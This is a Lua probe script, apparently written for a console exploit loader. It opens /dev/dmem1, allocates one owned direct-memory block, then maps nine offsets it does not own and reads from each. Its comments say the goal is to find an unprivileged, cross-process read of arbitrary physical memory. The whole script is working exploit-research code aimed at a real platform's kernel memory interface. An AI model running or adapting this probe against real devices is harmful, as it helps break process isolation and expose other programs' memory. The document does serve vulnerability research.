-- Does mmap(/dev/dmem1, offset) enforce that `offset` was allocated to US? If an un-owned offset maps
-- and yields data, that's unprivileged arbitrary-physical-DMEM read (cross-process). Test a range of
-- offsets against one owned baseline allocation. Loader survives userland faults, so reads are probed last.
syscall.resolve({ getpid=20, open=5, ioctl=54, mmap=0x1dd, set_chicken_switches=0x283 })
local function num(x) if type(x)=="number" then return x end return x:tonumber() end
local function errs() if get_error_string then return tostring(get_error_string()) end return "?" end
local function p(...) print(string.format(...)) end
local SIZE=0x4000
local BAD=num(uint64("0xffffffffffffffff"))
local fd
local function alloc() local a=memory.alloc(0x40); for i=0,7 do memory.write_qword(a+i*8,0) end
  memory.write_qword(a+0x10,SIZE); memory.write_qword(a+0x18,SIZE); memory.write_dword(a+0x20,1)
  return num(syscall.ioctl(fd,0xC0288011,a)), memory.read_qword(a) end
local function mapP(off) return uint64(syscall.mmap(0,SIZE,3,0x0E000001,fd,off)) end
local function valid(a) return num(a)~=BAD and num(a)>0 end

function main()
  p("[OOB] pid=%d", num(syscall.getpid()))
  num(syscall.set_chicken_switches(1))
  local pbuf=memory.alloc(0x20); memory.write_buffer(pbuf,"/dev/dmem1\0")
  fd=num(syscall.open(pbuf,2))
  local r,P1=alloc(); if r~=0 then p("[OOB] alloc fail %s",errs()); return end
  p("[OOB] owned P1=%s", hex(P1))

  -- candidate offsets NOT allocated to us (around P1, and absolute aperture probes)
  local cands = {
    {"P1(own)", P1},
    {"P1-0x4000", P1 - SIZE},
    {"P1+0x4000", P1 + SIZE},
    {"P1-0x100000", P1 - 0x100000},
    {"0x0", uint64(0)},
    {"0x100000000", uint64("0x100000000")},
    {"0x200000000", uint64("0x200000000")},
    {"0x300000000", uint64("0x300000000")},
    {"0x7F0000000", uint64("0x7F0000000")},
  }
  local mapped={}
  for _,c in ipairs(cands) do
    local va=mapP(c[2])
    local ok=valid(va)
    p("[OOB] mmap off=%-14s %s %s", c[1], ok and ("VA="..hex(va)) or "FAIL", ok and "" or errs())
    if ok then mapped[#mapped+1]={c[1],c[2],va} end
  end
  -- now read first bytes of each successfully-mapped region (loader survives faults)
  for _,m in ipairs(mapped) do
    p("[OOB] READ off=%-14s VA=%s", m[1], hex(m[3]))
    local w0=memory.read_qword(m[3]); local w1=memory.read_qword(m[3]+8)
    p("[OOB]   -> [0]=%s [8]=%s", hex(w0), hex(w1))
  end
  p("[OOB] done")
end
main()
